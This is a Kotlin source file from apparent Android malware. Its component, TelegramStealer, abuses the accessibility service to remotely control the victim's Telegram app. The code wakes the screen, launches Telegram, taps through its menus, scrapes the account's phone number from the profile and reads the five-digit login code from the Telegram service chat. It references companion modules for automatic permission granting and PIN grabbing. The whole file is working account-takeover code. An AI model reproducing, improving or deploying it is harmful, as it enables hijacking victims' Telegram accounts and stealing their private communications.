package team159.cc.steal

import android.content.Context
import android.util.Log
import android.view.accessibility.AccessibilityNodeInfo
import team159.cc.bg.UiAssistBridge
import team159.cc.perms.AutoGrantHandler
import team159.cc.screen.GestureInjector

object TelegramStealer {

    private const val TAG = "TgSteal"
    private const val TG_PKG = "org.telegram.messenger"

    private val PHONE_RE = Regex("""(\+\d[\d\s()\-]{6,20})""")

    private val PROFILE_TABS  = listOf("Profile", "Профиль", "Аккаунт", "Account")
    private val SETTINGS_TABS = listOf("Settings", "Настройки")
    private val CHATS_TABS    = listOf("Chats", "Чаты")

    private val AUTH_KW = listOf(
        "Код для входа", "Login code", "login code", "verification code",
        "code:", "Code:"
    )

    private val CODE_RE = Regex("""\b(\d{5})\b""")

    // ------------------------------------------------------------------
    // Public API
    // ------------------------------------------------------------------

    fun getPhone(context: Context): String? {
        Log.d(TAG, "getPhone: start")
        val svc = UiAssistBridge.getService() ?: run {
            Log.e(TAG, "getPhone: accessibility service not connected")
            return null
        }
        team159.cc.bg.ScreenWaker.wake(context)
        if (!UiAssistBridge.launchApp(context, TG_PKG)) {
            Log.e(TAG, "getPhone: failed to launch $TG_PKG")
            return null
        }
        Log.d(TAG, "getPhone: launched Telegram, waiting for foreground")

        val launchDeadline = System.currentTimeMillis() + 5000L
        while (System.currentTimeMillis() < launchDeadline) {
            if (svc.rootInActiveWindow?.packageName?.toString() == TG_PKG) break
            Thread.sleep(250)
        }

        var root = svc.rootInActiveWindow
        val pkg = root?.packageName?.toString()
        Log.d(TAG, "getPhone: foreground pkg=$pkg")
        if (pkg != TG_PKG) {
            Log.e(TAG, "getPhone: wrong foreground pkg, aborting")
            return null
        }

        // Если Telegram открыт в чате или другом под-экране, вкладки Profile/Settings
        // внизу не видны. Кнопка "Go back" (content-desc из dump.xml) означает, что мы
        // не на главном экране — кликаем её, чтобы вернуться к списку чатов.
        if (root != null && clickGoBack(root!!)) {
            Log.d(TAG, "getPhone: нажали Go back, ждём главный экран (до 2с)")
            // Жест асинхронный — поллим пока кнопка Go back не исчезнет
            val backDeadline = System.currentTimeMillis() + 2000L
            while (System.currentTimeMillis() < backDeadline) {
                Thread.sleep(150)
                val r = svc.rootInActiveWindow ?: continue
                if (!hasGoBackButton(r)) {
                    root = r
                    Log.d(TAG, "getPhone: вернулись на главный экран")
                    break
                }
            }
            if (root == null) root = svc.rootInActiveWindow
        }

        val root0 = root
        if (root0 != null) {
            var clicked = false
            for (tab in PROFILE_TABS) {
                if (clickNodeByText(root0, tab)) {
                    Log.d(TAG, "getPhone: clicked Profile tab '$tab'")
                    clicked = true
                    break
                }
            }
            if (!clicked) {
                Log.d(TAG, "getPhone: Profile tab not found, trying Settings tabs")
                for (tab in SETTINGS_TABS) {
                    if (clickNodeByText(root0, tab)) {
                        Log.d(TAG, "getPhone: clicked Settings tab '$tab'")
                        break
                    }
                }
            }
        }

        Log.d(TAG, "getPhone: polling for phone number (up to 2s)")
        val phoneDeadline = System.currentTimeMillis() + 2000L
        while (System.currentTimeMillis() < phoneDeadline) {
            Thread.sleep(150)
            val fresh = svc.rootInActiveWindow ?: continue
            val phone = extractPhone(fresh)
            if (phone != null) {
                Log.d(TAG, "getPhone: found phone=$phone")
                return phone
            }
        }
        Log.w(TAG, "getPhone: phone not found in profile tree")
        return null
    }

    fun readCode(context: Context): String? {
        Log.d(TAG, "readCode: start")
        val svc = UiAssistBridge.getService() ?: run {
            Log.e(TAG, "readCode: accessibility service not connected")
            return null
        }
        team159.cc.bg.ScreenWaker.wake(context)
        
        val root1 = svc.rootInActiveWindow ?: run {
            Log.e(TAG, "readCode: rootInActiveWindow is null")
            return null
        }
        var wentToChats = false
        for (tab in CHATS_TABS) {
            if (clickNodeByText(root1, tab)) {
                Log.d(TAG, "readCode: clicked Chats tab '$tab'")
                wentToChats = true
                break
            }
        }
        if (!wentToChats) {
            Log.d(TAG, "readCode: Chats tab not found, pressing Back")
            UiAssistBridge.globalAction("back")
        }
        Thread.sleep(150)

        val root2 = svc.rootInActiveWindow ?: run {
            Log.e(TAG, "readCode: root2 null after chats nav")
            return null
        }

        Log.d(TAG, "readCode: clicking Search")
        // Stock TG has a Search ImageButton (content-desc "Search").
        // AyuGram/forks show an inline EditText "Поиск чатов"/"Search chats" on the chats screen
        // instead — clicking it opens the same search flow.
        val searchOpened = clickByContentDescPrefix(root2, "Search") ||
                           clickInlineSearchField(root2)
        if (!searchOpened) {
            // No search path available — tap the Telegram service chat directly from the list.
            Log.w(TAG, "readCode: no search available, tapping Telegram from main chat list")
            if (!tapTelegramVerifiedInList(root2)) {
                Log.e(TAG, "readCode: main-list fallback also failed")
                return null
            }
        } else {
            Thread.sleep(200)  // give search screen time to fully open before typing

            // Find the search EditText and type "Telegram".
            // Always clear the field first — if it already contains "Telegram" from a
            // previous run, the search won't re-fire on the same text, so we'd be looking
            // at stale results.  Empty → "Telegram" guarantees a fresh query.
            val root2b = svc.rootInActiveWindow
            var searchEditText: AccessibilityNodeInfo? = null
            if (root2b != null) {
                val queue = ArrayDeque<AccessibilityNodeInfo>()
                queue.add(root2b)
                outer@ while (queue.isNotEmpty()) {
                    val n = queue.removeFirst()
                    if (n.className?.toString() == "android.widget.EditText") {
                        searchEditText = n
                        break@outer
                    }
                    for (i in 0 until n.childCount) n.getChild(i)?.let { queue.add(it) }
                }
            }
            var typedViaNode = false
            if (searchEditText != null) {
                searchEditText.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                Thread.sleep(30)
                // Step 1: clear existing content so TG re-triggers the live search
                val clearBundle = android.os.Bundle()
                clearBundle.putCharSequence(
                    AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, ""
                )
                searchEditText.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, clearBundle)
                Thread.sleep(50)
                // Step 2: type search query
                val setBundle = android.os.Bundle()
                setBundle.putCharSequence(
                    AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "Telegram"
                )
                val ok = searchEditText.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, setBundle)
                val actual = searchEditText.text?.toString() ?: ""
                Log.d(TAG, "readCode: ACTION_SET_TEXT ok=$ok actual='$actual'")
                typedViaNode = ok
            }
            if (!typedViaNode) {
                Log.d(TAG, "readCode: EditText not found, falling back to inputText()")
                UiAssistBridge.inputText(context, "Telegram")
            }
            // Поллим результаты поиска. Параллельно проверяем, не вставился ли буфер обмена
            // в поисковое поле (PinGrabber может кликнуть по EditText и вызвать чип буфера).
            var root3: AccessibilityNodeInfo? = null
            val resultsDeadline = System.currentTimeMillis() + 1200L
            while (System.currentTimeMillis() < resultsDeadline) {
                Thread.sleep(50)
                val r = svc.rootInActiveWindow ?: continue
                if (fixSearchFieldIfCorrupted(r)) { Thread.sleep(50); continue }
                val hasResults = r.findAccessibilityNodeInfosByText("Telegram")
                    ?.any { it.className?.toString() == "android.view.ViewGroup" } == true
                if (hasResults) { root3 = r; break }
            }
            if (root3 == null) {
                Log.w(TAG, "readCode: результаты поиска не появились за 1.2с, берём текущий root")
                root3 = svc.rootInActiveWindow
            }

            val root3Final = root3 ?: run {
                Log.e(TAG, "readCode: root3 null after search input")
                return null
            }
            Log.d(TAG, "readCode: clicking Telegram service chat")
            val chatClicked = if (clickTelegramChat(root3Final)) {
                true
            } else {
                Log.w(TAG, "readCode: search approach failed, trying main list")
                clickTelegramInMainList()
            }
            if (!chatClicked) {
                Log.e(TAG, "readCode: Telegram service chat not found")
                return null
            }
        }

        // Обе ветки (поиск и прямой список) приходят сюда.
        // Жест асинхронный, TG анимирует переход — поллим именно isInTelegramServiceChat,
        // а не просто packageName (он был TG_PKG ещё на экране поиска, что ломало проверку).
        var root4: AccessibilityNodeInfo? = null
        val chatDeadline = System.currentTimeMillis() + 3000L
        while (System.currentTimeMillis() < chatDeadline) {
            Thread.sleep(100)
            val r = svc.rootInActiveWindow ?: continue
            if (r.packageName?.toString() != TG_PKG) continue
            if (isInTelegramServiceChat(r)) { root4 = r; break }
        }
        if (root4 == null) {
            Log.e(TAG, "readCode: сервисный чат не открылся за 3с")
            return null
        }

        // Если чат открылся не у последнего сообщения, "Go to bottom" (content-desc из tgvniz.xml)
        // будет видна — жмём и ждём прокрутки, иначе parseCodeFromChat поймает старый код.
        val scrollRoot = svc.rootInActiveWindow ?: root4!!
        if (clickByContentDescPrefix(scrollRoot, "Go to bottom")) {
            Log.d(TAG, "readCode: нажали Go to bottom, ждём прокрутки")
            Thread.sleep(400)
            root4 = svc.rootInActiveWindow ?: root4
        }

        // Messages may not be rendered yet — poll up to 3 s for a code to appear.
        var code: String? = null
        val codeDeadline = System.currentTimeMillis() + 3000L
        while (System.currentTimeMillis() < codeDeadline) {
            val r = svc.rootInActiveWindow ?: run { Thread.sleep(150); continue }
            if (r.packageName?.toString() != TG_PKG) { Thread.sleep(150); continue }
            code = parseCodeFromChat(r)
            if (code != null) break
            Thread.sleep(150)
        }
        Log.d(TAG, "readCode: parsed code=$code")
        return code
    }

    // ------------------------------------------------------------------
    // Phone extraction
    // ------------------------------------------------------------------

    private fun extractPhone(root: AccessibilityNodeInfo): String? {
        // Strategy 1: find the "Mobile" / "Мобильный" label node, then check its parent
        // and siblings. In newer TG the FrameLayout holding the phone has text="Mobile: +7..."
        // but content-desc="", so the old content-desc check misses it.
        for (label in listOf("Mobile", "Мобильный")) {
            val nodes = root.findAccessibilityNodeInfosByText(label) ?: continue
            for (labelNode in nodes) {
                if (labelNode.text?.toString()?.trim() != label) continue
                val parent = labelNode.parent ?: continue
                val parentText = parent.text?.toString() ?: ""
                Log.d(TAG, "extractPhone: label='$label' parentText='$parentText'")
                PHONE_RE.find(parentText)?.let { return it.groupValues[1].trim() }
                // Siblings of the label may be the phone TextView
                for (i in 0 until parent.childCount) {
                    val sibling = parent.getChild(i) ?: continue
                    val st = sibling.text?.toString() ?: ""
                    Log.d(TAG, "extractPhone: sibling[$i]='$st'")
                    if (st.startsWith("+")) {
                        PHONE_RE.find(st)?.let { return it.groupValues[1].trim() }
                    }
                }
            }
        }

        // Strategy 2: BFS checking both text and content-desc for "Mobile:" prefix or "+" start
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            val cd   = node.contentDescription?.toString() ?: ""
            val text = node.text?.toString() ?: ""
            // pick whichever is longer — FrameLayout text may contain "Mobile: +7..."
            val hay = if (cd.length > text.length) cd else text
            if (hay.contains("Mobile:", ignoreCase = true) ||
                hay.contains("Мобильный:", ignoreCase = true)) {
                Log.d(TAG, "extractPhone: BFS Mobile hay='$hay'")
                PHONE_RE.find(hay)?.let { return it.groupValues[1].trim() }
            }
            if (text.startsWith("+")) {
                Log.d(TAG, "extractPhone: BFS + text='$text'")
                PHONE_RE.find(text)?.let { return it.groupValues[1].trim() }
            }
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { queue.add(it) }
            }
        }
        return null
    }

    // ------------------------------------------------------------------
    // Navigation helpers
    // ------------------------------------------------------------------

    // Возвращает true, если на текущем экране видна кнопка "Go back" (под-экран: чат, детали и т.д.)
    private fun hasGoBackButton(root: AccessibilityNodeInfo): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.contentDescription?.toString().equals("Go back", ignoreCase = true)) return true
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        return false
    }

    // Кликает кнопку "Go back" через GestureInjector.tapNode прямо на ImageView.
    // clickByContentDescPrefix нельзя использовать — clickableAncestor поднимается до
    // FrameLayout [0,0][1080,265] (весь тулбар), и тап попадает в заголовок чата, не в стрелку.
    private fun clickGoBack(root: AccessibilityNodeInfo): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.contentDescription?.toString().equals("Go back", ignoreCase = true)) {
                val b = android.graphics.Rect()
                node.getBoundsInScreen(b)
                Log.d(TAG, "clickGoBack: tapNode Go back cls=${node.className} bounds=$b")
                GestureInjector.tapNode(node)
                return true
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        Log.w(TAG, "clickGoBack: кнопка Go back не найдена в дереве")
        return false
    }

    private fun clickNodeByText(root: AccessibilityNodeInfo, text: String): Boolean {
        val matches = root.findAccessibilityNodeInfosByText(text) ?: return false
        for (node in matches) {
            if (node.text?.toString() == text) {
                val target = clickableAncestor(node) ?: node
                if (target.performAction(AccessibilityNodeInfo.ACTION_CLICK)) return true
            }
        }
        return false
    }

    private fun clickByContentDescPrefix(root: AccessibilityNodeInfo, prefix: String): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            val cd = node.contentDescription?.toString() ?: ""
            if (cd.startsWith(prefix, ignoreCase = true)) {
                val target = clickableAncestor(node) ?: node
                if (target.performAction(AccessibilityNodeInfo.ACTION_CLICK)) return true
            }
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { queue.add(it) }
            }
        }
        return false
    }

    private fun clickTelegramChat(root: AccessibilityNodeInfo): Boolean {
        // TG search exposes chat rows as ViewGroup with text="ChatName, Verified\n, subtitle".
        // Strategy 1: find the ViewGroup whose chat name (first token before ',' or '\n') is
        // exactly "Telegram" — skips "Telegram Premium", "Telegram News", EditText, etc.
        val matches = root.findAccessibilityNodeInfosByText("Telegram")
        if (matches != null) {
            for (node in matches) {
                val cls = node.className?.toString() ?: ""
                if (cls != "android.view.ViewGroup") continue
                val txt = node.text?.toString() ?: ""
                val chatName = txt.split(",", "\n").firstOrNull()?.trim() ?: ""
                Log.d(TAG, "clickTelegramChat: s1 candidate chatName='$chatName' txt='$txt'")
                if (chatName.equals("Telegram", ignoreCase = true)) {
                    val target = clickableAncestor(node) ?: node
                    Log.d(TAG, "clickTelegramChat: s1 gesture-tap, target cls=${target.className}")
                    GestureInjector.tapNode(target)
                    return true  // gesture is async; caller sleeps after this returns
                }
            }
        }
        // Strategy 2: section headers are FrameLayouts, real chat rows are ViewGroups.
        // Find the tallest RecyclerView and gesture-tap its first ViewGroup child.
        return clickFirstSearchResultItem(root)
    }

    private fun clickFirstSearchResultItem(root: AccessibilityNodeInfo): Boolean {
        var bestRV: AccessibilityNodeInfo? = null
        var bestHeight = 0
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.className?.toString() == "androidx.recyclerview.widget.RecyclerView") {
                val b = android.graphics.Rect()
                node.getBoundsInScreen(b)
                if (b.height() > bestHeight && node.childCount > 0) {
                    bestHeight = b.height()
                    bestRV = node
                }
            }
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { queue.add(it) }
            }
        }
        val rv = bestRV ?: run {
            Log.e(TAG, "clickFirstSearchResultItem: no RecyclerView found")
            return false
        }
        Log.d(TAG, "clickFirstSearchResultItem: RV childCount=${rv.childCount} height=$bestHeight")
        for (i in 0 until rv.childCount) {
            val child = rv.getChild(i) ?: continue
            val cls = child.className?.toString() ?: ""
            // Section headers ("Recent", "Chats", "Messages") are FrameLayouts.
            // Actual chat/channel result rows are ViewGroups — gesture-tap the first one.
            if (cls != "android.view.ViewGroup") {
                Log.d(TAG, "clickFirstSearchResultItem: skip child[$i] cls=$cls (not chat row)")
                continue
            }
            val b = android.graphics.Rect()
            child.getBoundsInScreen(b)
            val txt = child.text?.toString() ?: ""
            Log.d(TAG, "clickFirstSearchResultItem: tapNode child[$i] bounds=$b txt='$txt'")
            // dispatchGesture is async — caller sleeps after this returns true
            GestureInjector.tapNode(child)
            return true
        }
        Log.e(TAG, "clickFirstSearchResultItem: no ViewGroup child found")
        return false
    }

    // Если EditText поиска содержит что-то кроме "Telegram" (буфер обмена вставился),
    // перезаписывает его обратно. Возвращает true если поле было исправлено.
    private fun fixSearchFieldIfCorrupted(root: AccessibilityNodeInfo): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val n = queue.removeFirst()
            if (n.className?.toString() == "android.widget.EditText") {
                val ft = n.text?.toString() ?: ""
                if (ft.isNotEmpty() && !ft.trim().equals("Telegram", ignoreCase = true)) {
                    Log.w(TAG, "fixSearchField: поле испорчено ('$ft'), перезаписываем")
                    val b = android.os.Bundle()
                    b.putCharSequence(
                        AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "Telegram"
                    )
                    n.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, b)
                    return true
                }
                return false
            }
            for (i in 0 until n.childCount) n.getChild(i)?.let { queue.add(it) }
        }
        return false
    }

    // Returns true when the accessibility tree shows the Telegram service chat header.
    // The header FrameLayout has content-desc="Telegram, Verified\nService notifications"
    // and lives in the top bar (y < 300 px).
    private fun isInTelegramServiceChat(root: AccessibilityNodeInfo): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            val cd = node.contentDescription?.toString() ?: ""
            val b = android.graphics.Rect()
            node.getBoundsInScreen(b)
            if (b.bottom <= 300 && cd.startsWith("Telegram, Verified", ignoreCase = true)) {
                Log.d(TAG, "isInTelegramServiceChat: found header cd='$cd'")
                return true
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        return false
    }

    // AyuGram and some TG forks have an inline search EditText ("Поиск чатов" / "Search chats")
    // visible directly on the chats screen instead of a separate Search button.
    // Clicking it activates search so the rest of the typing flow works identically.
    private fun clickInlineSearchField(root: AccessibilityNodeInfo): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.className?.toString() == "android.widget.EditText" && node.isClickable) {
                val cd = node.contentDescription?.toString() ?: ""
                if (cd.contains("поиск", ignoreCase = true) ||
                    cd.contains("search", ignoreCase = true)) {
                    Log.d(TAG, "clickInlineSearchField: clicking EditText cd='$cd'")
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        return false
    }

    // Tap the Telegram service chat from the already-visible main chat list WITHOUT
    // pressing Back first.  Used when Search was never opened (e.g. blocked by a
    // notification banner).  Same detection logic as clickTelegramInMainList.
    private fun tapTelegramVerifiedInList(root: AccessibilityNodeInfo): Boolean {
        var bestRV: AccessibilityNodeInfo? = null
        var bestArea = 0L
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.className?.toString() == "androidx.recyclerview.widget.RecyclerView" &&
                node.isScrollable) {
                val b = android.graphics.Rect()
                node.getBoundsInScreen(b)
                val area = b.width().toLong() * b.height()
                if (area > bestArea && node.childCount > 0) {
                    bestArea = area
                    bestRV = node
                }
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        val rv = bestRV ?: run {
            Log.e(TAG, "tapTelegramVerifiedInList: no scrollable RecyclerView found")
            return false
        }
        Log.d(TAG, "tapTelegramVerifiedInList: RV childCount=${rv.childCount}")
        for (i in 0 until rv.childCount) {
            val child = rv.getChild(i) ?: continue
            if (child.className?.toString() != "android.view.ViewGroup") continue
            var hasBadgeView = false
            for (j in 0 until child.childCount) {
                if (child.getChild(j)?.className?.toString() == "android.view.View") {
                    hasBadgeView = true; break
                }
            }
            val b = android.graphics.Rect()
            child.getBoundsInScreen(b)
            Log.d(TAG, "tapTelegramVerifiedInList: child[$i] hasBadge=$hasBadgeView bounds=$b")
            if (hasBadgeView) {
                Log.d(TAG, "tapTelegramVerifiedInList: tapNode verified row child[$i]")
                GestureInjector.tapNode(child)
                return true
            }
        }
        Log.e(TAG, "tapTelegramVerifiedInList: no verified-badge row found")
        return false
    }

    // Fallback: dismiss search and find Telegram from the main chats list.
    // Chat rows in the main list have no text — the Telegram service account is
    // identified by a nested android.view.View child (verified-badge indicator).
    // Official accounts are the only rows that have such a child.
    private fun clickTelegramInMainList(): Boolean {
        val svc = UiAssistBridge.getService() ?: return false
        UiAssistBridge.globalAction("back")  // dismiss search
        Thread.sleep(300)
        val root = svc.rootInActiveWindow ?: return false

        // Find the main chats RecyclerView — largest scrollable one
        var bestRV: AccessibilityNodeInfo? = null
        var bestArea = 0L
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            if (node.className?.toString() == "androidx.recyclerview.widget.RecyclerView" &&
                node.isScrollable) {
                val b = android.graphics.Rect()
                node.getBoundsInScreen(b)
                val area = b.width().toLong() * b.height()
                if (area > bestArea && node.childCount > 0) {
                    bestArea = area
                    bestRV = node
                }
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { queue.add(it) }
        }
        val rv = bestRV ?: run {
            Log.e(TAG, "clickTelegramInMainList: no scrollable RecyclerView found")
            return false
        }
        Log.d(TAG, "clickTelegramInMainList: RV childCount=${rv.childCount}")

        // First ViewGroup that has a nested android.view.View child is an official/verified
        // account row — the Telegram service chat is expected to be the first such row.
        for (i in 0 until rv.childCount) {
            val child = rv.getChild(i) ?: continue
            if (child.className?.toString() != "android.view.ViewGroup") continue
            var hasBadgeView = false
            for (j in 0 until child.childCount) {
                if (child.getChild(j)?.className?.toString() == "android.view.View") {
                    hasBadgeView = true
                    break
                }
            }
            val b = android.graphics.Rect()
            child.getBoundsInScreen(b)
            Log.d(TAG, "clickTelegramInMainList: child[$i] hasBadge=$hasBadgeView bounds=$b")
            if (hasBadgeView) {
                Log.d(TAG, "clickTelegramInMainList: tapNode verified row child[$i]")
                GestureInjector.tapNode(child)
                return true
            }
        }
        Log.e(TAG, "clickTelegramInMainList: no verified-badge row found in main list")
        return false
    }

    private fun clickableAncestor(node: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        var cur = node.parent
        while (cur != null) {
            if (cur.isClickable) return cur
            cur = cur.parent
        }
        return null
    }

    // ------------------------------------------------------------------
    // Auth code extraction
    // ------------------------------------------------------------------

    private fun parseCodeFromChat(root: AccessibilityNodeInfo): String? {
        val codes = mutableListOf<String>()
        collectAuthCodes(root, CODE_RE, AUTH_KW, codes, 0)
        return codes.lastOrNull()
    }

    private fun collectAuthCodes(
        node: AccessibilityNodeInfo,
        codeRe: Regex,
        authKw: List<String>,
        out: MutableList<String>,
        depth: Int
    ) {
        if (depth > 25) return
        val text = (node.text?.toString()?.takeIf { it.isNotBlank() }) ?: node.contentDescription?.toString() ?: ""
        if (text.isNotEmpty()) {
            val hasKw = authKw.any { text.contains(it, ignoreCase = true) }
            if (hasKw) {
                codeRe.findAll(text).forEach { out.add(it.groupValues[1]) }
            }
        }
        for (i in 0 until node.childCount) {
            node.getChild(i)?.let { collectAuthCodes(it, codeRe, authKw, out, depth + 1) }
        }
    }
}
